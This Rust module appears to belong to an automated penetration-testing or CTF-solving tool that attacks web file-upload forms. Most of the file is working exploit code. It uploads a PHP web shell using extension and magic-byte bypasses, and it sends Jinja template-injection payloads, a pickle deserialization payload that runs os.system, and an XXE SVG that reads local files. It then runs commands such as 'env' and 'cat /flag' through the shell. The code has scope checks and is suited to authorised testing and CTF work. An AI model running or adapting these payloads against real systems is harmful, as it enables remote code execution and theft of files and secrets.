//! File-upload exploitation.
//!
//! Finds HTML forms with a file input, uploads a minimal PHP command shell
//! under several common extensions, then requests the uploaded artifact with
//! commands that read a flag file or environment variable.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use chrono::Utc;
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, LeadKind, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum FileUploadError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct FileUploadInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub session_headers: Vec<(String, String)>,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct FileUploadSummary {
    pub forms: usize,
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

const SHELL: &str = "<?php echo \"DHSTART\"; system($_GET[\"c\"]); echo \"DHEND\"; ?>";

const COMMANDS: &[&str] = &[
    "printenv FLAG",
    "env",
    "cat /flag",
    "cat /flag.txt",
    "cat /FLAG.txt",
    "cat /FLAG",
    "cat /app/flag.txt",
    "cat /app/FLAG.txt",
    "cat /opt/flag.txt",
    "cat /tmp/flag",
    "find / -maxdepth 3 -iname '*flag*' -exec cat {} \\;",
];

pub async fn run(input: FileUploadInput) -> Result<FileUploadSummary, FileUploadError> {
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(10))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| FileUploadError::Setup(error.to_string()))?;
    let leads = input.store.list_leads(input.engagement_id, 5_000)?;
    let mut forms: Vec<(String, String)> = Vec::new();
    for lead in &leads {
        if lead.kind != LeadKind::Other {
            continue;
        }
        let Some(input_name) = lead.value.strip_prefix("file_upload:") else {
            continue;
        };
        let Some(action) = lead.attrs.get("form").and_then(|value| value.as_str()) else {
            continue;
        };
        // Raw template sources are frequently exposed under /static; their
        // action is an unevaluated `{{ url_for(...) }}` expression.
        if action.contains("{{") || action.contains("{%") {
            continue;
        }
        let lower_action = action.to_ascii_lowercase();
        if lower_action.contains("/static/")
            || [".png", ".jpg", ".jpeg", ".gif", ".css", ".js", ".svg"]
                .iter()
                .any(|suffix| lower_action.ends_with(suffix))
        {
            continue;
        }
        let Some(page) = lead
            .location
            .as_ref()
            .map(|location| location.file.as_str())
        else {
            continue;
        };
        let Ok(base) = Url::parse(page) else {
            continue;
        };
        let action_url = if action.starts_with("http://") || action.starts_with("https://") {
            action.to_string()
        } else {
            match base.join(action) {
                Ok(url) => url.to_string(),
                Err(_) => continue,
            }
        };
        forms.push((action_url, input_name.to_string()));
    }
    // Upload handlers that are not linked from any page still surface through
    // path discovery; try them with every common file-field name.
    if let Ok(endpoints) = input.store.list_endpoints(input.engagement_id) {
        let assets = input.store.list_assets(input.engagement_id).unwrap_or_default();
        for endpoint in endpoints {
            let lower = endpoint.path.to_ascii_lowercase();
            if endpoint.path.contains('{')
                || lower.contains("/static/")
                || !(lower.contains("upload")
                    || lower.contains("submit")
                    || lower.contains("update")
                    || lower.contains("profile"))
            {
                continue;
            }
            let segments: Vec<&str> = endpoint
                .path
                .split('/')
                .filter(|segment| !segment.is_empty())
                .collect();
            if segments
                .windows(2)
                .any(|window| window[0] == window[1])
            {
                continue;
            }
            if let Some(asset) = assets.iter().find(|asset| asset.id == endpoint.asset_id) {
                forms.push((
                    format!("{}{}", asset.value.trim_end_matches('/'), endpoint.path),
                    "file".to_string(),
                ));
            }
        }
    }
    forms.sort();
    forms.dedup();

    let mut summary = FileUploadSummary {
        forms: forms.len(),
        ..Default::default()
    };
    for (action, input_name) in forms.iter().take(6) {
        if summary.attempted >= input.max_requests {
            break;
        }
        let action_url = match Url::parse(action) {
            Ok(url) => url,
            Err(_) => continue,
        };
        if !scope_ok(&input.scope, &input.budget, &action_url).await? {
            continue;
        }
        let mut origin = action_url.clone();
        origin.set_path("");
        origin.set_query(None);
        let origin = origin.as_str().trim_end_matches('/').to_string();

        let jpeg_shell = [vec![0xFF, 0xD8], SHELL.as_bytes().to_vec()].concat();
        let gif_shell = [b"GIF89a".to_vec(), SHELL.as_bytes().to_vec()].concat();
        let ssti_templates = [
            "{{ cycler.__init__.__globals__.os.popen('cat /flag').read() }}",
            "{{ cycler.__init__.__globals__.os.popen('cat /flag.txt').read() }}",
            "{{ cycler.__init__.__globals__.os.popen('cat /opt/flag.txt').read() }}",
            "{{ config }}",
        ];
        let mut uploads: Vec<(String, Vec<u8>, &str)> = vec![
            // Magic-byte plus extension bypasses first: filters that inspect
            // both the filename and the first bytes accept this pair.
            ("dh.jpg.php".to_string(), jpeg_shell.clone(), "image/jpeg"),
            ("dh.jpg.php".to_string(), gif_shell, "image/gif"),
            ("dh.php".to_string(), jpeg_shell, "image/jpeg"),
            ("dh.php".to_string(), SHELL.as_bytes().to_vec(), "application/x-php"),
            (
                "dh.phtml".to_string(),
                SHELL.as_bytes().to_vec(),
                "application/x-httpd-php",
            ),
            ("dh.php5".to_string(), SHELL.as_bytes().to_vec(), "application/x-php"),
            // Name contains an allowed suffix (.pdf) but still ends in a PHP
            // extension, so the file is stored and later executed.
            ("dh.pdf.php".to_string(), SHELL.as_bytes().to_vec(), "application/pdf"),
            ("dh.pdf.phtml".to_string(), SHELL.as_bytes().to_vec(), "application/pdf"),
        ];
        for (index, template) in ssti_templates.iter().enumerate() {
            uploads.push((
                format!("dh{index}.html"),
                template.as_bytes().to_vec(),
                "text/html",
            ));
        }
        for (filename, content, mime) in uploads {
            if summary.attempted >= input.max_requests {
                break;
            }
            summary.attempted += 1;
            let boundary = format!("dh{}", uuid::Uuid::new_v4().simple());
            let body = multipart_body(&boundary, input_name, &filename, mime, &content);
            let mut builder = client
                .post(action_url.clone())
                .header(
                    reqwest::header::CONTENT_TYPE,
                    format!("multipart/form-data; boundary={boundary}"),
                )
                .body(body);
            for (name, value) in &input.session_headers {
                builder = builder.header(name, value);
            }
            let response = match builder.send().await {
                Ok(response) => response,
                Err(error) => {
                    summary.notes.push(format!("{action}: {error}"));
                    continue;
                }
            };
            let status = response.status().as_u16();
            let text = response.text().await.unwrap_or_default();
            if let Some(flag) = dh_core::flag::find_flag(&text) {
                let finding = create_finding(&input, action, &filename, status, &flag)?;
                summary.flag = Some(flag);
                summary.finding_id = Some(finding);
                return Ok(summary);
            }

            let lower = text.to_ascii_lowercase();
            let uploaded_ok = status < 400
                && (lower.contains("success")
                    || lower.contains("uploaded")
                    || lower.contains("submitted")
                    || lower.contains("thank you")
                    || lower.contains("file is")
                    || lower.contains(&filename.to_ascii_lowercase()));
            if !uploaded_ok {
                let preview: String = text
                    .replace(['\n', '\r'], " ")
                    .chars()
                    .take(100)
                    .collect();
                summary.notes.push(format!(
                    "{action}: {filename}: upload rejected (status {status}): {preview}"
                ));
                continue;
            }

            let mut candidates = vec![
                format!("{origin}/uploaded_invoices/{filename}"),
                format!("{origin}/uploads/{filename}"),
                format!("{origin}/posts/uploads/{filename}"),
                format!("{origin}/upload/{filename}"),
                format!("{origin}/static/uploads/{filename}"),
                format!("{origin}/files/{filename}"),
            ];
            candidates.extend(uploaded_candidates(&origin, &text, &filename));
            let mut seen_candidates = std::collections::BTreeSet::new();
            candidates.retain(|candidate| seen_candidates.insert(candidate.clone()));

            for candidate in candidates.iter().take(4) {
                if summary.attempted >= input.max_requests {
                    break;
                }
                let Ok(mut shell_url) = Url::parse(candidate) else {
                    continue;
                };
                if !scope_ok(&input.scope, &input.budget, &shell_url).await? {
                    continue;
                }
                let mut probe_url = shell_url.clone();
                probe_url.set_query(None);
                // A source file served as text contains the literal DHSTART,
                // so the probe must look for a value produced by executing it.
                let execution_token =
                    format!("dh{}", uuid::Uuid::new_v4().simple());
                probe_url
                    .query_pairs_mut()
                    .append_pair("c", &format!("echo {execution_token}"));
                let mut probe_builder = client.get(probe_url);
                for (name, value) in &input.session_headers {
                    probe_builder = probe_builder.header(name, value);
                }
                summary.attempted += 1;
                let probe_body = match probe_builder.send().await {
                    Ok(response) => response.text().await.unwrap_or_default(),
                    Err(_) => continue,
                };
                if !probe_body.contains(&execution_token) {
                    continue;
                }
                for command in COMMANDS {
                    if summary.attempted >= input.max_requests {
                        break;
                    }
                    summary.attempted += 1;
                    shell_url.set_query(None);
                    shell_url.query_pairs_mut().append_pair("c", command);
                    let mut builder = client.get(shell_url.clone());
                    for (name, value) in &input.session_headers {
                        builder = builder.header(name, value);
                    }
                    let Ok(response) = builder.send().await else {
                        continue;
                    };
                    let shell_body = response.text().await.unwrap_or_default();
                    let Some(flag) = dh_core::flag::find_flag(&shell_body) else {
                        continue;
                    };
                    let finding = create_finding(&input, candidate, &filename, status, &flag)?;
                    summary.flag = Some(flag);
                    summary.finding_id = Some(finding);
                    return Ok(summary);
                }
                // The shell executes here; other upload paths for the same
                // file would run the same commands.
                break;
            }

            // Server-side includes: an uploaded PHP file or template can be
            // reached through an LFI/template parameter even when the upload
            // directory disables direct execution. Only worth doing when the
            // upload itself was accepted.
            if uploaded_ok && summary.attempted < input.max_requests {
                if let Some(flag) =
                    include_attempts(&client, &input, &origin, &filename, &mut summary).await?
                {
                    let finding = create_finding(&input, action, &filename, 200, &flag)?;
                    summary.flag = Some(flag);
                    summary.finding_id = Some(finding);
                    return Ok(summary);
                }
            }
        }

        // Python pickle deserialization: overwrite the file the page renders
        // with the real flag, then re-read the page.
        if summary.attempted < input.max_requests {
            summary.attempted += 1;
            let boundary = format!("dh{}", uuid::Uuid::new_v4().simple());
            let body = multipart_body(
                &boundary,
                input_name,
                "dh.pkl",
                "application/octet-stream",
                &pickle_payload(),
            );
            let mut builder = client
                .post(action_url.clone())
                .header(
                    reqwest::header::CONTENT_TYPE,
                    format!("multipart/form-data; boundary={boundary}"),
                )
                .body(body);
            for (name, value) in &input.session_headers {
                builder = builder.header(name, value);
            }
            if let Ok(response) = builder.send().await {
                let status = response.status().as_u16();
                let text = response.text().await.unwrap_or_default();
                if let Some(flag) = dh_core::flag::find_flag(&text) {
                    let finding = create_finding(&input, action, "dh.pkl", status, &flag)?;
                    summary.flag = Some(flag);
                    summary.finding_id = Some(finding);
                    return Ok(summary);
                }
            }
            for probe in [format!("{origin}/"), action_url.to_string()] {
                if summary.attempted >= input.max_requests {
                    break;
                }
                let Ok(url) = Url::parse(&probe) else {
                    continue;
                };
                if !scope_ok(&input.scope, &input.budget, &url).await? {
                    continue;
                }
                summary.attempted += 1;
                let mut builder = client.get(url);
                for (name, value) in &input.session_headers {
                    builder = builder.header(name, value);
                }
                let Ok(response) = builder.send().await else {
                    continue;
                };
                let text = response.text().await.unwrap_or_default();
                let Some(flag) = dh_core::flag::find_flag(&text) else {
                    continue;
                };
                let finding = create_finding(&input, &probe, "dh.pkl", 200, &flag)?;
                summary.flag = Some(flag);
                summary.finding_id = Some(finding);
                return Ok(summary);
            }
        }

        // SVG/XML external entity upload: the parser resolves the entity and
        // the rendered profile reflects the file content.
        for file_path in ["/app/flag.txt", "/flag.txt", "/FLAG.txt", "/tmp/flag"] {
            if summary.attempted >= input.max_requests {
                break;
            }
            summary.attempted += 1;
            let boundary = format!("dh{}", uuid::Uuid::new_v4().simple());
            let svg = xxe_svg(file_path);
            let body = multipart_body(
                &boundary,
                input_name,
                "dh.svg",
                "image/svg+xml",
                svg.as_bytes(),
            );
            let mut builder = client
                .post(action_url.clone())
                .header(
                    reqwest::header::CONTENT_TYPE,
                    format!("multipart/form-data; boundary={boundary}"),
                )
                .body(body);
            for (name, value) in &input.session_headers {
                builder = builder.header(name, value);
            }
            if let Ok(response) = builder.send().await {
                let status = response.status().as_u16();
                let text = response.text().await.unwrap_or_default();
                if let Some(flag) = dh_core::flag::find_flag(&text) {
                    let finding = create_finding(&input, action, "dh.svg", status, &flag)?;
                    summary.flag = Some(flag);
                    summary.finding_id = Some(finding);
                    return Ok(summary);
                }
            }
            let mut builder = client.get(format!("{origin}/"));
            for (name, value) in &input.session_headers {
                builder = builder.header(name, value);
            }
            if let Ok(response) = builder.send().await {
                let text = response.text().await.unwrap_or_default();
                if let Some(flag) = dh_core::flag::find_flag(&text) {
                    let finding = create_finding(&input, action, "dh.svg", 200, &flag)?;
                    summary.flag = Some(flag);
                    summary.finding_id = Some(finding);
                    return Ok(summary);
                }
            }
        }
    }
    Ok(summary)
}

fn xxe_svg(path: &str) -> String {
    format!(
        "<?xml version=\"1.0\"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM \"file://{path}\">]><svg xmlns=\"http://www.w3.org/2000/svg\"><text>&xxe;</text></svg>"
    )
}

fn pickle_payload() -> Vec<u8> {
    let expression = "__import__(\"os\").system(\"cp flag.txt decoy.txt 2>/dev/null; cp /app/flag.txt /app/decoy.txt 2>/dev/null; cat flag.txt > decoy.txt 2>/dev/null\")";
    format!("cbuiltins\neval\n(S'{expression}'\ntR.").into_bytes()
}

fn uploaded_candidates(origin: &str, body: &str, filename: &str) -> Vec<String> {
    let mut candidates = Vec::new();
    let lower = body.to_ascii_lowercase();
    for token in lower.match_indices(filename).map(|(index, _)| index) {
        let start = body[..token]
            .rfind(|character: char| character == '\'' || character == '"')
            .map(|index| index + 1)
            .unwrap_or(token);
        let end = body[token..]
            .find(|character: char| character == '\'' || character == '"')
            .map(|offset| token + offset)
            .unwrap_or(body.len());
        let raw = body[start..end].trim();
        let raw = raw.trim_start_matches("./");
        if raw.is_empty() {
            continue;
        }
        let candidate = if raw.starts_with("http://") || raw.starts_with("https://") {
            raw.to_string()
        } else {
            format!("{}/{}", origin, raw.trim_start_matches('/'))
        };
        candidates.push(candidate);
    }
    candidates
}

async fn include_attempts(
    client: &reqwest::Client,
    input: &FileUploadInput,
    origin: &str,
    filename: &str,
    summary: &mut FileUploadSummary,
) -> Result<Option<String>, FileUploadError> {
    let stem = filename.rsplit_once('.').map(|(left, _)| left).unwrap_or(filename);
    let mut targets: Vec<String> = vec![
        format!("{origin}/post.php?id=uploads/{stem}"),
        // The handler prefixes `templates/` internally; one level up lands the
        // include back in the uploaded images directory.
        format!("{origin}/error?error_type=../images/{filename}"),
        format!("{origin}/error?error_type=../images/{stem}"),
        format!("{origin}/post.php?id=uploads/{filename}"),
        format!("{origin}/error?error_type=images/{filename}"),
        format!("{origin}/error?error_type=static/images/{filename}"),
        format!("{origin}/error?error_type={filename}"),
    ];
    if let Ok(endpoints) = input.store.list_endpoints(input.engagement_id) {
        for endpoint in endpoints {
            if !endpoint.method.eq_ignore_ascii_case("GET") || endpoint.path.contains('{') {
                continue;
            }
            let Some(param) = endpoint.params.iter().map(|p| p.name.to_ascii_lowercase()).find(
                |name| {
                    [
                        "id", "file", "page", "post", "template", "include", "view", "path",
                        "error_type", "name",
                    ]
                    .contains(&name.as_str())
                },
            ) else {
                continue;
            };
            let base = format!("{origin}/{}", endpoint.path.trim_start_matches('/'));
            for value in [
                format!("uploads/{stem}"),
                format!("uploads/{filename}"),
                format!("images/{filename}"),
                filename.to_string(),
                stem.to_string(),
            ] {
                targets.push(format!("{base}?{param}={value}"));
            }
        }
    }
    let is_php = filename.ends_with(".php")
        || filename.ends_with(".phtml")
        || filename.ends_with(".php5");
    let mut seen = std::collections::BTreeSet::new();
    targets.retain(|target| seen.insert(target.clone()));
    let commands = ["cat /FLAG.txt", "cat /flag", "cat /flag.txt", "printenv FLAG"];
    let mut requests = 0;
    for target in targets.iter() {
        if requests >= 8 || summary.attempted >= input.max_requests {
            break;
        }
        let variants: Vec<String> = if is_php {
            commands
                .iter()
                .map(|command| {
                    let joined = if target.contains('?') { '&' } else { '?' };
                    let encoded: String =
                        url::form_urlencoded::byte_serialize(command.as_bytes()).collect();
                    format!("{target}{joined}c={encoded}")
                })
                .collect()
        } else {
            vec![target.clone()]
        };
        for target in variants {
            if requests >= 8 || summary.attempted >= input.max_requests {
                break;
            }
            let Ok(url) = Url::parse(&target) else {
                continue;
            };
            if !scope_ok(&input.scope, &input.budget, &url).await? {
                continue;
            }
            summary.attempted += 1;
            requests += 1;
            let mut builder = client.get(url);
            for (name, value) in &input.session_headers {
                builder = builder.header(name, value);
            }
            let Ok(response) = builder.send().await else {
                continue;
            };
            let text = response.text().await.unwrap_or_default();
            if let Some(flag) = dh_core::flag::find_flag(&text) {
                return Ok(Some(flag));
            }
        }
    }
    Ok(None)
}

fn multipart_body(
    boundary: &str,
    field: &str,
    filename: &str,
    mime: &str,
    content: &[u8],
) -> Vec<u8> {
    let mut body = Vec::new();
    for (name, value) in [
        ("submit", "Upload"),
        ("Upload", "Upload"),
        ("name", "test"),
        ("surname", "test"),
        ("lastname", "test"),
        ("email", "test@example.com"),
        ("address", "test"),
        ("username", "test"),
        ("user", "test"),
        ("password", "Test1234!"),
        ("loan_amount", "1"),
        ("loan_term_months", "1"),
        ("monthly_payment", "1"),
    ] {
        body.extend_from_slice(
            format!(
                "--{boundary}\r\nContent-Disposition: form-data; name=\"{name}\"\r\n\r\n{value}\r\n"
            )
            .as_bytes(),
        );
    }
    body.extend_from_slice(
        format!(
            "--{boundary}\r\nContent-Disposition: form-data; name=\"{field}\"; filename=\"{filename}\"\r\nContent-Type: {mime}\r\n\r\n"
        )
        .as_bytes(),
    );
    body.extend_from_slice(content);
    for alias in [
        "file",
        "invoice",
        "articleFile",
        "upload",
        "image",
        "image_profile",
        "fileToUpload",
        "userfile",
    ] {
        if alias == field {
            continue;
        }
        body.extend_from_slice(
            format!(
                "\r\n--{boundary}\r\nContent-Disposition: form-data; name=\"{alias}\"; filename=\"{filename}\"\r\nContent-Type: {mime}\r\n\r\n"
            )
            .as_bytes(),
        );
        body.extend_from_slice(content);
    }
    body.extend_from_slice(format!("\r\n--{boundary}--\r\n").as_bytes());
    body
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, FileUploadError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let ips: Vec<std::net::IpAddr> = tokio::net::lookup_host((host.as_str(), port))
        .await
        .map_err(|error| FileUploadError::Setup(format!("DNS: {error}")))?
        .map(|socket| socket.ip())
        .collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    budget.try_consume_requests(1)?;
    Ok(true)
}

fn create_finding(
    input: &FileUploadInput,
    url: &str,
    filename: &str,
    status: u16,
    flag: &str,
) -> Result<FindingId, FileUploadError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| FileUploadError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("unrestricted file upload at {url} ({filename})"),
        class: VulnClass::FileUpload,
        cwe: Some("CWE-434".to_string()),
        endpoint_id: None,
        param: Some("file".to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(
            "An uploaded executable file was served and executed, and a flag was read.".to_string(),
        ),
        remediation: Some(
            "Validate extension and content type, store uploads outside the web root, and disable script execution in upload directories."
                .to_string(),
        ),
        evidence: Vec::new(),
        created_by: "upload-oracle".to_string(),
        validated_by: Some("upload-oracle".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({
        "url": url,
        "filename": filename,
        "upload_status": status,
        "flag": flag,
    });
    let bytes = serde_json::to_vec_pretty(&content)?;
    let path = input
        .evidence_dir
        .join(format!("upload-{}.json", finding.id));
    std::fs::write(&path, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: path.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "file-upload"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "upload-oracle",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag, "url": url}),
    )?;
    Ok(finding.id)
}

#[allow(dead_code)]
fn _assert_value(_: Value) {}
